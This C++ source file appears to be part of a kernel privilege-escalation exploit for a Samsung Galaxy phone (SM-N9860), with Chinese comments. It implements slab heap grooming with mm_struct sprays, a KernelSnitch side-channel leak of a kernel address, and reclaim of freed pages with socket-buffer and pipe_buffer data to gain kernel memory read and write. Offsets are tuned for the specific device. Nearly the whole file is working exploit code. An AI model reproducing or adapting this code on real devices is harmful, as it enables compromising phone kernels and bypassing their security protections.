#include <cstring>
#include <cstdlib>
#include <cstdio>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sched.h>
#include "tools.h"
#include "const.h"

/* 由 main.cpp 注入：读一个内核 u64（读原语 read_link_direct 封装）。返回 *(addr)。 */
unsigned long (*g_read_u64)(unsigned long addr) = nullptr;

/* KernelSnitch 身份区间（mm_struct 所在直映射 RAM 区）。N9860 = 12GB RAM，
 * 直映射基址 0xffffffc000000000，区间取前 12GB（按真机 /proc/iomem 可校准）。 */
#ifndef KERNELSNITCH_IDENTITY_START
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#endif
#ifndef KERNELSNITCH_IDENTITY_END
#define KERNELSNITCH_IDENTITY_END 0xffffffc300000000ULL
#endif

#include "ksnitch.h"

#define MM_STRUCT_SZ 0x400        /* Note20U slabinfo: 1024 B, 32 objs/slab */
#define MM_ORDER 3
#define ORDER3_SIZE (4096UL << MM_ORDER)     /* 0x8000 */
#define MM_OBJS_PER_SLAB (ORDER3_SIZE / MM_STRUCT_SZ)  /* 32 */
#define SKB_SEND_SIZE (ORDER3_SIZE * 2)      /* 0x10000 */
#define SKB_FRAG_BIAS 0
#define SKB_DATA_DELTA (-3712LL)  /* Note20U: 64KB 发送被拆成 header(3712)+frag(32K)，
                                   * skb_buf[3712]->回收页 base，故 fake 对象偏移要减 3712。
                                   * 3712 = SKB_MAX_HEAD(0) = 4096 - ALIGN(sizeof(skb_shared_info)=336,64)=384。
                                   * 由 SM-N9860 源码 af_unix.c + skbuff.h 算出（含 KNOX uid/pid/knox_mark 12B）。 */
#define KSNITCH_COLLISIONS 4

static unsigned char *skb_buf;

/* ---- mm_struct 堆喷 ---- */
static pid_t clone_child(void) {
  pid_t child = syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0);
  if (child == 0) {
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    if (getppid() == 1) _exit(0);
    for (;;) pause();
  }
  return child;
}

/* 泄漏子进程：在子进程里跑 find_collisions（测的是子进程自己的 mm_struct 哈希） */
static struct kernelsnitch_shared_state *g_ks;
static pid_t clone_leak_child(void) {
  pid_t child = syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0);
  if (child == 0) {
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    if (getppid() == 1) _exit(1);
    kernelsnitch_find_collisions(g_ks);
    _exit(0);
  }
  return child;
}

static int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return open(path, O_RDONLY);
}

static void kill_child(pid_t child) {
  if (child <= 0) return;
  kill(child, SIGKILL);
  waitpid(child, NULL, 0);
}

/* ---- SKB 回收（对齐 Root-My-Galaxy util.c 2296~2495：SO_SNDBUF=1MB + 整形 + 多次 sendmsg） ---- */
static int reclaim_sv[2];
static int pcp_shaping_sv[2];

static void skb_spray_init(void) {
  socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv);
  int sndbuf = 1 << 20;  /* 1MB，保证 64KB 能整体塞进发送缓冲 */
  setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  int fl = fcntl(reclaim_sv[0], F_GETFL, 0);
  if (fl >= 0) fcntl(reclaim_sv[0], F_SETFL, fl | O_NONBLOCK);
  socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv);
  skb_buf = (unsigned char *)malloc(SKB_SEND_SIZE);
}

/* 整形：先送进临时 socket 再把临时 socket 关掉，让 PCP 里的 order-3 页“腾空” */
static void skb_shape(void) {
  struct iovec iov = {.iov_base = skb_buf, .iov_len = SKB_SEND_SIZE};
  struct msghdr msg = {0};
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;
  sendmsg(pcp_shaping_sv[0], &msg, 0);
  close(pcp_shaping_sv[0]);
  close(pcp_shaping_sv[1]);
}

/* 回收：把 payload 送进 reclaim socket，让 SKB 数据抢到刚释放的 order-3 页（base） */
static void skb_reclaim_send(size_t sends) {
  struct iovec iov = {.iov_base = skb_buf, .iov_len = SKB_SEND_SIZE};
  struct msghdr msg = {0};
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;
  for (size_t i = 0; i < sends; ++i) {
    ssize_t sent = sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT);
    if (sent <= 0) break;
  }
}

/* ---- 载体 payload 构建（carrier.cpp 的 carrier_build_skb，spray 侧 extern 调用）---- */

/* ---- 主流程：mm_struct 堆喷 -> 打洞 -> KernelSnitch 泄漏 -> SKB 回收 ---- */
static void pin_to_core0(void) {
  cpu_set_t set;
  CPU_ZERO(&set);
  CPU_SET(0, &set);
  sched_setaffinity(0, sizeof(set), &set);
}

unsigned long carrier_spray_page(void) {
  Print print("spray");
  pin_to_core0();  /* 绑 CPU0：mm_struct 分配/打洞/SKB 回收都在同一 CPU 的 PCP */
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  const size_t m = MM_OBJS_PER_SLAB;   /* 32 */

  /* k40 结构：prepare(32 slab 背景填充) + spray(6 slab) + pre(31) + leak + post(32)。
   * leak child 卡在 pre 之后的第 32 个槽，打洞后它的 slab 最后被 memfd close 清空回 buddy。 */
  const size_t prepare_cnt = 32 * m;
  const size_t spray_cnt = 16 * m;   /* 16 slab：更多 full→partial 过渡，flush 更可靠 */
  const size_t pre_cnt = m - 1;
  const size_t post_cnt = m;

  pid_t *prep_kids = (pid_t *)calloc(prepare_cnt, sizeof(pid_t));
  int *prep_fds = (int *)calloc(prepare_cnt, sizeof(int));
  pid_t *spray_kids = (pid_t *)calloc(spray_cnt, sizeof(pid_t));
  int *spray_fds = (int *)calloc(spray_cnt, sizeof(int));
  pid_t *pre_kids = (pid_t *)calloc(pre_cnt, sizeof(pid_t));
  int *pre_fds = (int *)calloc(pre_cnt, sizeof(int));
  pid_t *post_kids = (pid_t *)calloc(post_cnt, sizeof(pid_t));
  int *post_fds = (int *)calloc(post_cnt, sizeof(int));
  if (!prep_kids || !prep_fds || !spray_kids || !spray_fds || !pre_kids || !pre_fds || !post_kids || !post_fds) {
    print("alloc failed");
    return 0;
  }

  /* 1) prepare + spray：clone + memfd */
  for (size_t i = 0; i < prepare_cnt; ++i) {
    prep_kids[i] = clone_child();
    prep_fds[i] = open_memfd(prep_kids[i]);
  }
  for (size_t i = 0; i < spray_cnt; ++i) {
    spray_kids[i] = clone_child();
    spray_fds[i] = open_memfd(spray_kids[i]);
  }

  /* 2) KernelSnitch setup */
  g_ks = kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 0, 0);

  /* 3) pre(31) + leak + post(32)：leak child 精确落在 pre 所在 slab 的第 32 槽 */
  for (size_t i = 0; i < pre_cnt; ++i) pre_kids[i] = clone_child();
  pid_t leak = clone_leak_child();
  for (size_t i = 0; i < post_cnt; ++i) post_kids[i] = clone_child();

  /* 4) 开 memfd（pre / leak / post），挂住 mm_struct */
  for (size_t i = 0; i < pre_cnt; ++i) pre_fds[i] = open_memfd(pre_kids[i]);
  int leak_fd = leak > 0 ? open_memfd(leak) : -1;
  for (size_t i = 0; i < post_cnt; ++i) post_fds[i] = open_memfd(post_kids[i]);

  /* 5) kill pre + post + spray 子进程（mm_struct 仍被 memfd 挂住） */
  for (size_t i = 0; i < pre_cnt; ++i) kill_child(pre_kids[i]);
  for (size_t i = 0; i < post_cnt; ++i) kill_child(post_kids[i]);
  for (size_t i = 0; i < spray_cnt; ++i) kill_child(spray_kids[i]);
  if (leak > 0) waitpid(leak, NULL, 0);

  /* 6) bruteforce */
  if (!kernelsnitch_found_collisions(g_ks)) {
    print("KernelSnitch: collisions not found");
    kernelsnitch_cleanup(g_ks);
    for (size_t i = 0; i < prepare_cnt; ++i) kill_child(prep_kids[i]);
    return 0;
  }
  kernelsnitch_bruteforce(g_ks);
  unsigned long leaked = kernelsnitch_cleanup(g_ks);
  if (leaked == (unsigned long)-1) {
    print("KernelSnitch: mm_struct not found");
    for (size_t i = 0; i < prepare_cnt; ++i) kill_child(prep_kids[i]);
    return 0;
  }
  unsigned long base = leaked & ~(ORDER3_SIZE - 1);
  unsigned long payload_base = base + SKB_DATA_DELTA;
  print("leaked mm=", leaked, " base=", base, " payload_base=", payload_base);

  /* 7) 建 socket + 构建 payload（去掉整形：整形页会抢 free_area[3] 链头，导致 frag 不落 base） */
  skb_spray_init();
  memset(skb_buf, 0, SKB_SEND_SIZE);
  extern void carrier_build_skb(unsigned char *buf, unsigned long payload_base);
  carrier_build_skb(skb_buf, payload_base);
  // skb_shape();

  /* 8) 造 ≥8 个 full→partial 过渡（每个过渡 put_cpu_partial 只记 1 个 free 对象，
   *    pobjects 累计 >cpu_partial(6) 才触发 flush，把 partial slab 推进节点列表凑够 nr_partial≥5）；
   *    最后关 leak，leak slab 变空 → discard 回 buddy。 */
  for (size_t i = 0; i < pre_cnt; ++i) { if (pre_fds[i] >= 0) close(pre_fds[i]); }          /* slab39: 31 free + leak live → 1 过渡 */
  for (size_t i = 0; i < post_cnt - 1; ++i) { if (post_fds[i] >= 0) close(post_fds[i]); }   /* slab40: 31 free + 1 live → 1 过渡 */
  for (size_t s = 0; s < spray_cnt / m; ++s) {                                              /* 6 个 spray slab: 各 1 free → 6 过渡 */
    size_t idx = s * m;
    if (spray_fds[idx] >= 0) close(spray_fds[idx]);
  }
  for (volatile int y = 0; y < 1; ++y) sched_yield();
  if (leak_fd >= 0) { close(leak_fd); leak_fd = -1; }                                       /* slab39 变空 → discard */

  /* 8.5) 不再读 page->private(order) 重算 frag（读原语寄生写污染 struct page 0x30 导致 slab panic）。
   *       改为回收后由 carrier.cpp 按 fake_fops 签名扫描定位真实 frag。 */

  /* 9) reclaim：SKB 数据抢到 base（紧接 discard，避免竞态）。
   *     SKIP_RECLAIM=1 时跳过，供 FRAGTEST 读 discard 后 base 的 page->flags。 */
  if (!getenv("SKIP_RECLAIM"))
    skb_reclaim_send(4);

  /* 10) 清理 prepare 背景子进程 */
  for (size_t i = 0; i < prepare_cnt; ++i) kill_child(prep_kids[i]);

  free(prep_kids); free(prep_fds); free(spray_kids); free(spray_fds);
  free(pre_kids); free(pre_fds); free(post_kids); free(post_fds);
  return base;
}

/* ---- SKB 链定位：发送一次 SKB，供 FINDFRAG 顺着 socket 读 frag 真址 ---- */
int skb_chain_prepare(void) {
  Print print("chain");
  skb_spray_init();
  memset(skb_buf, 0, SKB_SEND_SIZE);
  extern void carrier_build_skb(unsigned char *buf, unsigned long payload_base);
  carrier_build_skb(skb_buf, 0);
  skb_reclaim_send(1);
  print("chain send done");
  return reclaim_sv[1];
}

/* ---- 在【当前进程】里泄漏自己的 mm_struct（不用 fork 子进程）---- */
unsigned long leak_my_mm(void) {
  Print print("leakmm");
  print("leakmm start");
  pin_to_core0();
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  struct kernelsnitch_shared_state *ks =
      kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 0, 0);
  print("leakmm setup done");
  kernelsnitch_find_collisions(ks);
  print("leakmm collisions done");
  if (!kernelsnitch_found_collisions(ks)) {
    print("collisions not found");
    kernelsnitch_cleanup(ks);
    return 0;
  }
  kernelsnitch_bruteforce(ks);
  print("leakmm bruteforce done");
  unsigned long mm = kernelsnitch_cleanup(ks);
  print("my mm=", ultohex(mm));
  return mm;
}

/* ---- pipe_buffer 物理读写：pipe 回收（pipe buffer 数组落到 base）---- */
#define PIPE_BUFFER_SLOTS 32
#define PIPE_DRAIN 240
#define PIPE_RECLAIM 240
int pipe_fds_drain[PIPE_DRAIN][2];
int pipe_fds_reclaim[PIPE_RECLAIM][2];

static void make_pipe(int pipefd[2]) {
  pipe(pipefd);
  fcntl(pipefd[0], F_SETPIPE_SZ, PIPE_BUFFER_SLOTS * 4096);
}

// 在 carrier_spray_page（mm leak + SKB 持有）之后，关 SKB 释放 base，用 pipe buffer 回收
unsigned long pipe_reclaim_page(void) {
  struct rlimit rl = {4096, 4096};
  setrlimit(RLIMIT_NOFILE, &rl);
  unsigned long base = carrier_spray_page();
  if (!base) return 0;
  for (int i = 0; i < PIPE_DRAIN; i++) make_pipe(pipe_fds_drain[i]);
  pin_to_core0();
  close(reclaim_sv[0]);
  close(reclaim_sv[1]);
  for (int i = 0; i < PIPE_RECLAIM; i++) make_pipe(pipe_fds_reclaim[i]);
  return base;
}
